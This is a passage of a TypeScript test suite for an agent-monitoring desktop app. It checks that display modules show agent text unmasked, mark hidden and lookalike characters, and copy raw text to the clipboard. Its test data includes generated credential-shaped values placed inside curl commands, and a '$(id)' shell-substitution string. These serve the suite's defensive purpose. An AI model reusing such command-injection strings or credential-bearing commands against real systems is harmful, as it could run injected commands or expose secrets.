/**
 * Spec 120 stage 2 slice 2a-1 (FR-441, T558): the window's desk family shows agent text as the agent app sent it. Invented values, built at
 * run time from random letters (no committed secret shape), shaped like what the masks hid: a token-shaped word (`ghp_` and 36 letters), an
 * API key (`sk-proj-` and 40), a URL with a user and password, a Windows network path with `user:pw@` in its server part, a home folder.
 * Each surface is fed them and must show each one whole (or in the surface's own plain reading, named where it applies), with its own assert:
 *  1. mdplain.js: unesc, plain, excerpt; spec 012 FR-513 (#2113, from PR #2141): a network path keeps both lead separators, every other
 *     Markdown escape is undone as before;
 *  2. liveact.js: the readout (thinking, reply), the monitor (block, strict), the phrase and the tool name; control codes are still stripped
 *     (spec 097 FR-031, not masking); #2113 on the readout and the monitor;
 *  3. helpercard.js: a card's task, result and name; #2113;
 *  4. notes.js and notesscreen.js: a row, the search (finds a note by the token) and the no-match line;
 *  5. slashsuggest.js: a row's view and tooltip;
 *  6. sandboxtext.js: the tooltip's reason and the details' left-out folders;
 *  7. mcpwords.js: Copy diagnostics copies the error as the screen shows it (Q43), labelled `Error`;
 *  8. profileeditor.js: a folder path in the place text, the folder choice and the header tooltip;
 *  9. app.js's own definitions, cut out of its source and run (deskText, plainExcerpt, labelText, chipArg, chipArgs, heldLine, shownTool,
 *     intentText, replyExcerpt, shutReply, toolTask);
 * 10. a source check (comments blanked with marker-scan.ts' withoutComments, also on a copy with Windows line ends): the window modules of the
 *     desk family call no mask; app.js no longer defines or calls the desk family's masks; the announcement mask is the only reader of
 *     `homeMask`; the readout, the monitor and the phrase of liveact.js read no mask.
 * 11. spec 120 FR-447 (owner decision 2026-12-07): the three Copy handlers (Copy diagnostics, the Notes drawer's Copy, the tool chip's Copy) put the RAW
 *     planted text on the clipboard byte for byte, while the screen still shows the marks (RAW-DIAG, RAW-NOTE, RAW-CHIP, RAW-SCREEN, RAW-SRC).
 * 12. spec 120 slice 2a-2 part 1: the chat's notes, announcements, toasts, strips, titles and names (each surface run from app.js in jsdom).
 * 13. spec 120 slice 2a-2 part 2: the question card, the MCP form and the Autopilot question (2a), with the real DurbarMD (marked, DOMPurify): text as sent,
 *     marks, markup and javascript: links never an element, a link with a hidden character in its address not a link, the read-out lines, the raw answer keys;
 *     the permission card (2b): the whole command as sent, its markers, its cut by code point (no Allow on a cut card), the sandbox and scope lines, the
 *     lookalike line, the grant label and the waiting line, liveact.js AS_SENT against main's unchanged mask path.
 * 14. spec 120 slice 2a-2 part 3: without mdplain.js the marks fail closed (app.js's one closed marker; liveact.js, sandboxtext.js and profileeditor.js show none of
 *     the text); section 10 pins that app.js names none of the window's mask modules, the page loads no safetext.js and nothing in the page reads DurbarSafeText.
 * `npm run test:window-as-sent`. No credits.
 */
import './safetext-shared'; // the compiled shared module for safetext.js and mdplain.js (HIDDEN_CHARS, the visible marks)
import * as assert from 'assert';
import { randomInt } from 'crypto';
import * as fs from 'fs';
import * as path from 'path';
import * as vm from 'vm';
import { withoutComments } from './marker-scan';
import './mcpshown-base';
import { argsAsSentEvent } from '../src/main/toolargs';
import { createToolArgCopies } from '../src/main/toolargcopy';
import * as shared from '../src/shared/redact';
const outward = <E extends Parameters<typeof argsAsSentEvent>[0]>(e: E, values: string[] = []): E => argsAsSentEvent(e, values);

const ROOT = path.join(__dirname, '..', '..');
const R = path.join(ROOT, 'src', 'renderer');
let n = 0;
const ok = (c: unknown, m: string): void => { assert.ok(c, m); n++; };
const eq = (a: unknown, b: unknown, m: string): void => { assert.deepStrictEqual(a, b, m); n++; };
const ABC = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
const rnd = (k: number): string => Array.from({ length: k }, () => ABC[randomInt(ABC.length)]).join('');
const user = 'u' + rnd(7).toLowerCase(), pw = 'P' + rnd(13);
const bs = '\\';
const V = {
  tok: ['gh', 'p_', rnd(36)].join(''),
  key: ['s', 'k-', 'proj-', rnd(40)].join(''),
  url: 'https://' + user + ':' + pw + '@api.example.test/v1/items?k=' + rnd(20),
  unc: bs + bs + user + ':' + pw + '@srv01' + bs + 'share' + bs + 'notes.txt',
  home: '/home/' + user + '/proj/a.txt',
};
const UNC2113 = bs + bs + 'srv01' + bs + 'share' + bs + 'a.txt';
const ALL = Object.values(V);
/* the values a plain reading keeps whole (it drops `_` as Markdown emphasis, so the `ghp_` word is checked in its plain form) */
const plainOf = (v: string): string => v.replace(/_/g, '');
/* FR-441's visible marks (review of #2351, Ruben's side F1, F3): each surface gets the same text with these hidden, control and direction characters; the marks
   must show and no raw character may stay. `flat` surfaces (Copy diagnostics) turn them into blanks instead: only the raw characters are checked there */
const HID = ['\u202e', '\u200b', '\u200c', '\u200d', '\u2060', '\ufeff', '\x07', '\x00', '\u2028'];
const CC = 'p' + HID.join('q') + 'r';
const MARKS = HID.map((c) => '\u27e6U+' + c.codePointAt(0)!.toString(16).toUpperCase().padStart(4, '0') + '\u27e7');
const marksOk = (out: unknown, what: string, flat = false): void => {
  const o = String(out);
  const raw = HID.filter((c) => o.includes(c)).map((c) => 'U+' + c.codePointAt(0)!.toString(16));
  eq(raw, [], `MARKS ${what}: no raw hidden character stays`);
  if (!flat) { const miss = MARKS.filter((m) => !o.includes(m)); eq(miss, [], `MARKS ${what}: every hidden character shows as its mark`); }
};

// 1. mdplain.js
const MP = require(path.join(R, 'mdplain.js')) as { unesc(t: unknown): string; plain(t: unknown, c?: boolean): string; plainKeep(t: unknown, c?: boolean): string; plainMarks(t: unknown): string; excerpt(t: unknown): string };
{
  for (const v of ALL) {
    eq(MP.unesc('see ' + v + ' now'), 'see ' + v + ' now', 'mdplain unesc shows the value as sent: ' + v.slice(0, 4));
    ok(MP.excerpt('**Done.** see ' + v + ' now').includes(plainOf(v)), 'mdplain excerpt shows the value (plain): ' + v.slice(0, 4));
  }
  eq(MP.excerpt('**Done.** All `tests` pass.\n```\ncode\n```'), 'Done. All tests pass. code', 'mdplain excerpt: Markdown made plain, a code block as the word "code"');
  eq(MP.plainMarks('[a link](https://x.test) **b** #1613'), 'a link b #1613', 'mdplain plainMarks: a link to its text, marks out, # kept');
  ok((MP as unknown as { hasShared(): boolean }).hasShared(), 'mdplain reads the shared HIDDEN_CHARS (handed in by safetext-shared.ts)');
  marksOk((MP as unknown as { shown(t: string): string }).shown(CC), 'mdplain shown');
  marksOk(MP.excerpt('**x** ' + CC), 'mdplain excerpt');
  eq((MP as unknown as { shown(t: string): string }).shown('a\tb\nc'), 'a\tb\nc', 'mdplain shown: tab and line ends stay');
  { const sh = (t: string): string => (MP as unknown as { shown(t: string): string }).shown(t);
    for (const [what, t] of [['a Persian word with its non-joiner', 'می\u200cخواهم'], ['a Devanagari conjunct with its joiner', 'क\u094d\u200dष'], ['an emoji family', '\u{1F468}\u200d\u{1F469}\u200d\u{1F467}'], ['an emoji with its variation selector', '\u26a0\ufe0f ok'], ['a keycap', '1\ufe0f\u20e3']] as Array<[string, string]>)
      eq(sh(t), t, 'JOINERS mdplain shown keeps the joiners ' + what + ' needs');
    eq(sh('pay\u200dpal'), 'pay\u27e6U+200D\u27e7pal', 'JOINERS a joiner inside a Latin word is marked (it only hides something there)');
    /* review of PR 2351, round 3: only between letters of ONE script that writes with joiners (Ruben's side's IDNA CONTEXTJ rule); each wrong case has its own assert */
    const J = '\u27e6U+200D\u27e7';
    for (const [what, t, want] of [['Han', '\u4e2d\u200d\u6587', '\u4e2d' + J + '\u6587'], ['Hangul', '\ud55c\u200d\uad6d', '\ud55c' + J + '\uad6d'], ['Hebrew', '\u05e9\u200d\u05dc', '\u05e9' + J + '\u05dc'],
      ['Thai', '\u0e01\u200d\u0e02', '\u0e01' + J + '\u0e02'], ['combining marks in Latin text', 'e\u0301\u200d\u0301x', 'e\u0301' + J + '\u0301x'], ['a variation selector inside a number', '1\ufe0f00', '1\u27e6U+FE0F\u27e700'],
      ['two scripts (Arabic then Latin)', '\u0627\u200db', '\u0627' + J + 'b'], ['a text-style selector after an emoji', '\u26a0\ufe0e', '\u26a0\u27e6U+FE0E\u27e7'],
      ['two different joining scripts (Arabic then Devanagari)', '\u0627\u200d\u0915', '\u0627' + J + '\u0915'], ['an Arabic letter then an Arabic-Indic digit', '\u0645\u200d\u0663', '\u0645' + J + '\u0663'],
      ['an Arabic letter then an Arabic comma', '\u0645\u200d\u060c', '\u0645' + J + '\u060c'], ['an emoji then a Latin letter', '\u{1F468}\u200da', '\u{1F468}' + J + 'a']] as Array<[string, string, string]>)
      eq(sh(t), want, 'JOINERS marked: ' + what); }
  // spec 012 FR-513 (issue #2113): the cases of PR #2141, on the display reading
  for (const [what, t] of [['at the start', UNC2113 + ' is open'], ['after a blank', 'open ' + UNC2113 + ' now'], ['in quotes', 'open "' + UNC2113 + '"'], ['in brackets', 'open (' + UNC2113 + ')'], ['after a colon', 'path:' + UNC2113]] as Array<[string, string]>) {
    eq(MP.unesc(t), t, '#2113 unesc keeps the lead of a network path ' + what);
    ok(MP.excerpt(t).includes(UNC2113), '#2113 excerpt shows a network path whole ' + what + ': ' + MP.excerpt(t));
  }
  eq(MP.unesc(bs + bs + '?' + bs + 'C:' + bs + 'x'), bs + bs + '?' + bs + 'C:' + bs + 'x', '#2113 a device path lead (two backslashes and a question mark) stays');
  eq(MP.unesc(bs + bs + 'Ünc' + bs + 'share'), bs + bs + 'Ünc' + bs + 'share', '#2113 a non-ASCII server name keeps the lead');
  eq(MP.unesc('ghp' + bs + '_x'), 'ghp_x', '#2113 an escaped underscore is still undone');
  eq(MP.unesc('a' + bs + bs + 'b'), 'a' + bs + 'b', '#2113 a doubled backslash inside a word is still one');
  eq(MP.unesc(bs.repeat(4) + 'x'), bs.repeat(2) + 'x', '#2113 four backslashes are still two');
  eq(MP.unesc(bs + bs + ' x'), bs + ' x', '#2113 a doubled backslash before a blank is still one');
  eq(MP.unesc(bs + bs + '$(id)'), bs + '$(id)', '#2113 a doubled backslash before a shell mark is still one');
  eq(MP.unesc(bs + '*x' + bs + '*'), '*x*', '#2113 escaped stars are still undone');
}

// 2. liveact.js
type Feed = { onEvent(id: string, e: Record<string, unknown>, x?: Record<string, unknown>): boolean; of(id: string): { text: string; lines: string; long: string; tool: string } | null;
  screen(id: string): { t: string }[]; block(raw: string, k?: string): { t: string }[]; strict(raw: string, k?: string): { t: string }[] };
const L = require(path.join(R, 'liveact.js')) as { create(o?: unknown): Feed; phrase(o: { kind: string; tool: string; label: string }): string; toolName(t: unknown, m?: unknown): string };
{
  const all = (ls: { t: string }[]): string => ls.map((l) => l.t).join('\n');
  for (const v of ALL) {
    const f = L.create();
    f.onEvent('a', { type: 'thinking', reasoningId: 'r1', delta: 'Reading ' + v + ' now. ' });
    ok(f.of('a')!.text.includes(plainOf(v)), 'readout (thinking) shows the value: ' + v.slice(0, 4) + ': ' + f.of('a')!.text);
    f.onEvent('a', { type: 'output', delta: 'Wrote ' + v + ' as asked. ' });
    ok(f.of('a')!.text.includes(plainOf(v)), 'readout (reply) shows the value: ' + v.slice(0, 4));
    ok(all(f.block('see ' + v + ' done.', 'reply')).includes(plainOf(v)), 'monitor block shows the value: ' + v.slice(0, 4));
    ok(all(f.strict('Allow run curl ' + v + ' ?', 'q')).includes(plainOf(v)), 'monitor strict line shows the value: ' + v.slice(0, 4));
    ok(L.phrase({ kind: 'run', tool: 'bash', label: 'curl ' + v }).includes(v), 'phrase shows the value as sent: ' + v.slice(0, 4));
  }
  eq(L.toolName('mcp__' + V.tok), 'mcp__' + V.tok, 'tool name (no mask): a token-shaped name as sent');
  eq(L.toolName('\x1b[31mgrep\x1b[0m'), 'grep', 'tool name (no mask): control codes still stripped');
  eq(L.toolName(''), 'tool', 'tool name (no mask): an empty name is the word tool');
  { const f = L.create(); f.onEvent('a', { type: 'thinking', reasoningId: 'r1', delta: 'Read ' + CC + ' now. ' }); marksOk(f.of('a')!.text, 'readout (thinking)');
    f.onEvent('a', { type: 'output', delta: 'Wrote ' + CC + ' ok. ' }); marksOk(f.of('a')!.text, 'readout (reply)');
    marksOk(f.block('see ' + CC + ' done.', 'reply').map((l) => l.t).join(' '), 'monitor block'); marksOk(f.strict('Allow ' + CC + '?', 'q').map((l) => l.t).join(' '), 'monitor strict line');
    marksOk(L.phrase({ kind: 'run', tool: 'bash', label: 'echo ' + CC }), 'phrase'); marksOk(L.toolName('mcp_' + CC), 'tool name (no mask)'); }
  const g = L.create();
  eq(all(g.block('see \x1b[31m' + V.key + '\x1b[0m\x07 done.', 'reply')), 'see ' + V.key + '\u27e6U+0007\u27e7 done.', 'monitor: escape sequences still stripped (spec 097 FR-031), a stray control shown as its mark (FR-441), the value shown');
  ok(!/\x1b/.test(L.phrase({ kind: 'run', tool: 'bash', label: 'echo \x1b]0;t\x07' + V.key })), 'phrase: control codes still stripped');
  // spec 012 FR-513 (#2113): the readout and the monitor keep both lead separators
  eq(g.block('see ' + UNC2113 + ' done.', 'reply').map((l) => l.t).join('\n'), 'see ' + UNC2113 + ' done.', '#2113 monitor: a network path keeps both lead separators');
  const f = L.create();
  f.onEvent('a', { type: 'thinking', reasoningId: 'r1', delta: 'Reading ' + UNC2113 + ' now. ' });
  eq(f.of('a')!.text, 'Thinking: Reading ' + UNC2113 + ' now.', '#2113 desk readout: a network path keeps both lead separators');
}

// 3. helpercard.js
const CT = require(path.join(R, 'cuttext.js')) as { cutText(t: string, n: number): string };
{
  const HC = require(path.join(R, 'helpercard.js')) as { create(d: unknown): { view(h: unknown, level: number): unknown } };
  const C = HC.create({ excerpt: (t: string, m: number) => CT.cutText(MP.excerpt(t), m), text: (t: string) => (MP as unknown as { shown(t: string): string }).shown(t), toolLabel: (_t: string, l: string, m: number) => CT.cutText((MP as unknown as { markHidden(t: string): string }).markHidden(String(l).trim()), m), /* as app.js's HXC passes them (deskText, plainExcerpt, labelText; pinned below) */
    toolName: (t: string) => L.toolName(t), cut: (t: string, m: number) => CT.cutText(t, m), fmtTok: (k: number) => String(k) });
  const textOf = (v: unknown): string => JSON.stringify(v);
  for (const v of ALL) {
    const h = { name: 'Helper ' + v, parent: 'Ada', status: 'done', word: 'Done', sub: { task: 'Read ' + v, result: 'Wrote ' + v + ' ok.' }, task: 'Read ' + v };
    const out = textOf(C.view(h, 2));
    ok(out.includes(JSON.stringify(plainOf(v)).slice(1, -1)), 'helper card shows the value (plain): ' + v.slice(0, 4) + ': ' + out.slice(0, 200));
  }
  {
    const all = (x: unknown): string => typeof x === 'string' ? x : x && typeof x === 'object' ? Object.values(x as object).map(all).join(' ') : '';
    marksOk(all(C.view({ name: 'N' + CC, parent: 'Ada', status: 'done', word: 'Done', sub: { task: 'Read ' + CC, result: 'Wrote ' + CC + ' ok.' }, task: 'Read ' + CC }, 2)), 'helper card (lines, title, aria-label)'); }
  const out = textOf(C.view({ name: 'H', parent: 'Ada', status: 'done', word: 'Done', sub: { task: 'Read ' + UNC2113, result: 'Wrote ' + UNC2113 + ' ok.' }, task: 'Read ' + UNC2113 }, 2));
  ok(out.includes(JSON.stringify(UNC2113).slice(1, -1)), '#2113 helper card: a network path keeps both lead separators');
}

// 4. notes.js, notesscreen.js
{
  const DN = require(path.join(R, 'notes.js')) as { rowView(nt: unknown, show: unknown, who?: string): { title: string; excerpt: string };
    search(g: unknown, q: string, rank: unknown, show?: unknown): { session: unknown[]; folder: unknown[] }; noMatch(q: string, x?: unknown): string };
  const show = { text: (t: string) => (MP as unknown as { shown(t: string): string }).shown(t), excerpt: (t: string, m: number) => CT.cutText(MP.excerpt(t), m) };
  for (const v of ALL) {
    const nt = { id: 'n1', rev: 1, title: 'T ' + v, text: 'Use ' + v + ' for the deploy.', createdAt: Date.now(), from: 'agent' };
    const rv = DN.rowView(nt, show, 'Ada');
    ok(rv.title.includes(v), 'notes row title shows the value: ' + v.slice(0, 4));
    ok(rv.excerpt.includes(plainOf(v)), 'notes row excerpt shows the value (plain): ' + v.slice(0, 4));
    ok(DN.rowView(nt, undefined, 'Ada').title.includes(v), 'notes row with no reading given: as written, never empty: ' + v.slice(0, 4));
    const g = DN.search({ session: [nt], folder: [] }, v.slice(0, 12), null, (t: string) => MP.unesc(t));
    eq(g.session.length, 1, 'notes search finds the note by the value: ' + v.slice(0, 4));
    ok(DN.noMatch(v).includes(v.slice(0, 40)), 'notes no-match line names the typed words: ' + v.slice(0, 4));
  }
  { const rv = DN.rowView({ id: 'n9', rev: 1, title: 'T ' + CC, text: 'Use ' + CC, createdAt: Date.now(), from: 'agent' }, show, 'Ada'); marksOk(rv.title, 'notes row title'); marksOk(rv.excerpt, 'notes row excerpt'); }
  const NS = require(path.join(R, 'notesscreen.js')) as { filter(g: unknown, q: string, s: unknown, r: unknown, show: unknown): { open: unknown[] } };
  const nt = { id: 'n2', rev: 1, title: 'x', text: 'key ' + V.key, createdAt: Date.now(), from: 'agent' };
  eq(NS.filter({ open: [nt], done: [] }, V.key.slice(0, 15), DN.search, null, (t: string) => MP.unesc(t)).open.length, 1, 'notes screen filter finds the note by the value');
}

// 5. slashsuggest.js
{
  const SL = require(path.join(R, 'slashsuggest.js')) as { view(x: unknown, show?: unknown): { name: string; description: string }; tip(x: unknown, show: unknown, cut: unknown): string };
  for (const v of ALL) {
    const x = { name: 'deploy', description: 'Deploy with ' + v, source: 'project', kind: 'command', where: '.claude/commands/deploy.md' };
    ok(SL.view(x, (t: string) => MP.unesc(t)).description.includes(v), '"/" list row shows the value: ' + v.slice(0, 4));
    ok(SL.view(x).description.includes(v), '"/" list row with no reading given: as written: ' + v.slice(0, 4));
    ok(SL.tip(x, (t: string) => MP.unesc(t), (t: string, m: number) => CT.cutText(t, m)).includes(v.slice(0, 30)), '"/" list tooltip shows the value: ' + v.slice(0, 4));
  }
  { const sh = (t: string): string => (MP as unknown as { shown(t: string): string }).shown(t), x = { name: 'n' + CC, description: 'd ' + CC, source: 'project', kind: 'command', where: 'w' };
    const v = SL.view(x, sh); marksOk(v.name + ' ' + v.description, '"/" list row'); marksOk(SL.tip(x, sh, (t: string, m: number) => CT.cutText(t, m)), '"/" list tooltip'); }
}

// 6. sandboxtext.js
{
  const SB = require(path.join(R, 'sandboxtext.js')) as { tooltip(s: unknown, app: string): string; details(s: unknown, app: string): string };
  const off = { state: 'off', covers: ['shell'], reason: 'Off: ' + V.unc + ' could not be read' };
  ok(SB.tooltip(off, 'Claude Code').includes(V.unc), 'sandbox tooltip shows main\'s reason as sent');
  const on = { state: 'on', covers: ['shell'], mechanism: 'bubblewrap', leftOut: [V.home, V.unc] };
  const d = SB.details(on, 'Claude Code');
  ok(d.includes(V.home) && d.includes(V.unc), 'sandbox details name the left-out folders as sent: ' + d.slice(0, 160));
  marksOk(SB.tooltip({ state: 'off', covers: ['shell'], reason: 'Off ' + CC }, 'Claude Code'), 'sandbox tooltip');
  marksOk(SB.details({ state: 'on', covers: ['shell'], mechanism: 'bubblewrap', leftOut: ['/w/' + CC] }, 'Claude Code'), 'sandbox details');
}

// 7. mcpwords.js: Copy diagnostics (Q43)
{
  const W = require(path.join(R, 'mcpwords.js')) as { diagnostics(o: unknown): string };
  const t = W.diagnostics({ server: 'github', entry: { status: 'failed', error: 'connect ' + V.url + ' refused', transport: 'http' }, app: 'Claude Code', appVersion: '2.1.0' });
  ok(t.includes(V.url), 'Copy diagnostics copies the error as the screen shows it (Q43): ' + t);
  ok(/\nError: /.test(t) && !/masked/i.test(t), 'Copy diagnostics labels it Error, not masked');
  (W as unknown as { useShared(m: unknown): boolean }).useShared(require('../src/shared/redact'));
  /* owner decision 2026-12-07 (spec 120 FR-447): Copy diagnostics copies the RAW text, no mark and no blank; the byte-for-byte tests of the three copies are section 11 */
  const d = W.diagnostics({ server: 's' + CC, entry: { status: 'failed', error: 'e ' + CC, transport: 't' + CC }, app: 'A' + CC, appVersion: '1' + CC });
  ok(d.includes('Error: e ' + CC) && d.includes('Server: s' + CC), 'Copy diagnostics copies the hidden characters as sent (RAW-DIAG)');
}

// 8. profileeditor.js
{
  const PE = require(path.join(R, 'profileeditor.js')) as (w?: unknown) => { placeText(f: unknown): string; folderOption(f: unknown): { text: string; title: string }; headTitle(f: unknown): string };
  const pure = typeof PE === 'function' ? PE(null) : (PE as unknown as ReturnType<typeof PE>);
  const p = V.unc.replace(/notes\.txt$/, 'proj');
  eq(pure.headTitle({ path: p }), p, 'profile editor header tooltip: the path as written');
  eq(pure.folderOption({ path: p }).title, p, 'profile editor folder choice tooltip: the path as written');
  eq(pure.placeText({ scope: 'folder', folder: p }), 'this folder (proj)', 'profile editor place text: the folder\'s base name');
  marksOk(pure.headTitle({ path: '/w/' + CC }), 'profile editor header tooltip'); marksOk(pure.folderOption({ path: '/w/' + CC }).title, 'profile editor folder choice'); marksOk(pure.placeText({ scope: 'folder', folder: '/w/' + CC }), 'profile editor place text');
}

// 9. app.js's own definitions, cut out of its source and run
const APP_RAW = fs.readFileSync(path.join(R, 'app.js'), 'utf8');
const APP = APP_RAW.replace(/\r\n/g, '\n').split('\n');
const one = (head: string): string => { const ls = APP.filter((l) => l.startsWith(head)); assert.strictEqual(ls.length, 1, `app.js has one line ${head}`); return ls[0]; };
const upto = (head: string, end: (l: string) => boolean): string => { const i = APP.findIndex((l) => l.startsWith(head)); assert.ok(i >= 0, head); let j = i; while (!end(APP[j])) j++; return APP.slice(i, j + 1).join('\n'); };
{
  const PAGE = [one('const marksClosed='), one('const MDP='), one('const deskText='), one('const showPath='), one('const shownPath='), upto('const deskTip=', (l) => l.endsWith('};')), one('const plainExcerpt='), one('const SHORT='), one('const labelText='), one('const toolArg='), one('function toolLabel('),
    upto('const toolKind=', (l) => l.endsWith("return 'tool';};")), one('const OUT_SHOWN='), upto('function chipArg(', (l) => l === '}'), one('const editLabel='), one('const ARGS_MAX='), one('const chipArgs='),
    upto('function heldLine(', (l) => l === '}'), one('const shownTool='), one('const PERM_LINE='), one('const intentText='), one('function replyExcerpt('), one('function shutReply('), upto('function toolTask(', (l) => l.includes("return shownTool(e.tool)"))].join('\n');
  /* the window's old masks (gone since slice 2a-2 part 3), stubbed so a mutant that reads one again shows the stub's word and fails at its own "shows the value" assert (not at a ReferenceError) */
  const STUB = '[stub mask]', stub = (): string => STUB;
  const win = vm.createContext({ window: { DurbarMdPlain: MP, DurbarLiveAct: L }, DurbarCutText: CT, vis: (a: { st: string }) => a.st,
    safeMask: stub, homeMask: stub, SAFE: { mask: stub, ready: true }, STX: { maskRaw: stub, maskLabel: stub, unesc: stub }, RED: { redact: stub, maskSecretCommand: stub, maskSecretUrl: stub, maskHomePaths: stub },
    LIVE_MASK: { redact: stub, cmd: stub, url: stub, home: stub },
    EV: { summary: () => ({ text: '' }), displayPath: (p: string) => ({ name: p }) }, kindTag: () => '', remoteTag: () => '', stWord: () => 'Working', taskOf: (a: { task: string }) => a.task });
  vm.runInContext(PAGE + '\nthis.P={deskTip,shownPath,deskText,plainExcerpt,labelText,chipArg,chipArgs,heldLine,shownTool,intentText,replyExcerpt,shutReply,toolTask};', win);
  const P = (win as unknown as { P: Record<string, (...a: unknown[]) => unknown> }).P;
  for (const v of ALL) {
    eq(P.deskText('Task: ' + v), 'Task: ' + v, 'app deskText (desk title, tooltip, aria-label, Real office task) shows the value: ' + v.slice(0, 4));
    ok(String(P.plainExcerpt('**Done.** ' + v, 600)).includes(plainOf(v)), 'app plainExcerpt (reply excerpts, sub-agent lines) shows the value (plain): ' + v.slice(0, 4));
    eq(P.labelText('  curl ' + v + '  ', 400), 'curl ' + v, 'app labelText (task line tool label) shows the value: ' + v.slice(0, 4));
    const c = P.chipArg('bash', 'curl -H "Authorization: Bearer ' + v + '"\n  ' + v) as { label: string; full: string };
    ok(c.label.includes(v) && c.full.includes('\n  ' + v), 'app chipArg (chip line, open command, Copy) shows the value with its line breaks: ' + v.slice(0, 4));
    const ca = P.chipArgs({ tool: 'bash', args: { command: 'echo ' + v } }) as { label: string; ask: boolean };
    ok(ca.label.includes(v) && ca.ask === false, 'app chipArgs: the value shown, Copy does not ask (the window hid nothing): ' + v.slice(0, 4));
    eq(P.heldLine('run with ' + v + '\nsecond line'), 'run with ' + v, 'app heldLine (held prompts) shows the person\'s prompt: ' + v.slice(0, 4));
    ok(String(P.intentText('Working on ' + v)).includes(plainOf(v)), 'app intentText (working and error intents) shows the value (plain): ' + v.slice(0, 4));
    ok(String(P.replyExcerpt({ lastOutput: 'Done with ' + v })).includes(plainOf(v)), 'app replyExcerpt (grown desk) shows the value (plain): ' + v.slice(0, 4));
    ok(String(P.shutReply({ lastOutput: 'Done with ' + v, st: 'done' }, 200)).includes(plainOf(v)), 'app shutReply (couch, dream cloud, peek card) shows the value (plain): ' + v.slice(0, 4));
    ok(String(P.toolTask({ tool: 'bash', args: { command: 'curl ' + v } }, '/w', 400)).includes(v), 'app toolTask (a card\'s task line) shows the value: ' + v.slice(0, 4));
  }
  eq((P.chipArgs({ tool: 'bash', args: { command: 'ls' }, argsMasked: true }) as { ask: boolean }).ask, true, 'app chipArgs: Copy still asks when main says its own mask changed the argument (stage 3)');
  eq(P.shownTool('mcp__' + V.tok), 'mcp__' + V.tok, 'app shownTool: a token-shaped tool name as sent');
  eq(P.deskText(UNC2113), UNC2113, '#2113 app deskText: a network path keeps both lead separators');
  marksOk(P.deskTip({ name: 'Ada', role: 'Dev', task: 'Fix ' + CC }), 'app deskTip (desk title and tooltip)');
  marksOk(P.shownPath('/w/' + CC), 'app shownPath (room heads, rail, folder tooltips)');
  marksOk(P.deskText(CC), 'app deskText'); marksOk(P.plainExcerpt('**x** ' + CC, 600), 'app plainExcerpt'); marksOk(P.labelText(CC, 400), 'app labelText (task line label)');
  { const c = P.chipArg('bash', 'echo ' + CC) as { label: string; full: string }; marksOk(c.label, 'app chipArg line'); marksOk(c.full, 'app chipArg open command'); }
  marksOk(P.heldLine('run ' + CC), 'app heldLine (held prompts)'); marksOk(P.intentText('Working on ' + CC), 'app intentText'); marksOk(P.replyExcerpt({ lastOutput: 'Done ' + CC }), 'app replyExcerpt');
  marksOk(P.shutReply({ lastOutput: 'Done ' + CC, st: 'done' }, 200), 'app shutReply'); marksOk(P.toolTask({ tool: 'bash', args: { command: 'echo ' + CC } }, '/w', 400), 'app toolTask'); marksOk(P.shownTool('t' + CC), 'app shownTool');
}

const pending: Array<Promise<void>> = [];
// 11. spec 120 FR-447, owner decision 2026-12-07: every Copy puts the RAW text the agent sent on the clipboard; the marks of FR-441 are for the screen only.
//     Each of the three copies is driven through its own handler with one planted text and the clipboard text compared byte for byte.
{
  const RAWT = 'a‮b \u{1F468}‍\u{1F469} क्‍ष pay‍pal ﻿X \x07   end';
  const bytes = (t: unknown): string => Buffer.from(String(t), 'utf8').toString('hex');
  const same = (got: unknown, want: string, m: string): void => { eq(bytes(got), bytes(want), m); };
  const screen = (MP as unknown as { shown(t: string): string }).shown(RAWT);
  ok(screen.includes('⟦U+202E⟧') && screen.includes('⟦U+FEFF⟧') && !screen.includes('‮'), 'RAW-SCREEN: the screen still shows the marks for the planted text: ' + screen);
  // (a) Copy diagnostics: the real builder, then the handler of screens.js with a clipboard stub
  {
    const W = require(path.join(R, 'mcpwords.js')) as { diagnostics(o: unknown): string };
    const t = W.diagnostics({ server: 'github', entry: { status: 'failed', error: RAWT, transport: 'http' }, app: 'Claude Code', appVersion: '2.1.0' });
    ok(t.includes('\nError: ' + RAWT), 'RAW-DIAG: the diagnostics hold the error byte-equal to the text sent');
    ok(!t.includes('\u27e6'), 'RAW-DIAG: no mark on the clipboard text');
    const te = W.diagnostics({ server: 'github', entry: { status: 'failed', error: RAWT + ' pre\x1b[2Jmid\x1b]0;title\x07post lone\x1b' }, app: 'Claude Code' });
    ok(te.includes('\nError: ' + RAWT + ' premidpost lone') && !te.includes('\x1b'), 'ESC-OUT: the diagnostics drop terminal sequences (as the screen does) and keep the rest byte-equal');
    ok((MP as unknown as { TERMINAL: RegExp }).TERMINAL instanceof RegExp, 'ESC-OUT: the terminal sequences have one definition, TERMINAL of mdplain.js');
    const SCR = fs.readFileSync(path.join(R, 'screens.js'), 'utf8').replace(/\r\n/g, '\n');
    const i = SCR.indexOf('  async function copyText('), j = SCR.indexOf('  const btnRow=');
    const code = SCR.slice(i, j);
    let copied: string | null = null;
    const win = vm.createContext({ window: { DurbarMcpWords: W }, X: { toast: () => ({ classList: { add: () => undefined } }) }, esc: (x: string) => x, navigator: { clipboard: { writeText: async (x: string) => { copied = x; } } } });
    vm.runInContext(code + '\nthis.go=copyDiagnostics;', win);
    pending.push((win as unknown as { go(s: string, x: unknown, a: string, v: string): Promise<void> }).go('github', { status: 'failed', error: RAWT, transport: 'http' }, 'Claude Code', '2.1.0')
      .then(() => { same((copied || '').split('\nError: ')[1], RAWT, 'RAW-DIAG-HANDLER: the diagnostics handler puts the error on the clipboard byte-equal'); }));
  }
  // (b) the Notes drawer's copy: openNoteMenu's own click handler, on a note whose text holds the planted characters
  {
    const page = [one('const marksClosed='), one('const MDP='), one('const deskText='), upto('function openNoteMenu(', (l) => l === '}')].join('\n');
    let copied: string | null = null; const handlers: Record<string, (e: unknown) => void> = {};
    const el = (): Record<string, unknown> => ({ style: {}, setAttribute: () => undefined, getBoundingClientRect: () => ({ width: 1, height: 1 }), addEventListener: (t: string, f: (e: unknown) => void) => { handlers[t] = f; }, querySelector: () => ({}), querySelectorAll: () => [] });
    const win = vm.createContext({ window: { DurbarMdPlain: MP }, document: { createElement: el, body: { appendChild: () => undefined }, contains: () => false }, innerWidth: 1000, innerHeight: 800, esc: (x: string) => String(x), closeModeMenu: () => undefined, focusIn: () => undefined,
      toast: () => ({ classList: { add: () => undefined } }), navigator: { clipboard: { writeText: (x: string) => { copied = x; return Promise.resolve(); } } } });
    vm.runInContext(page + '\nthis.open=openNoteMenu;this.deskText=deskText;', win);
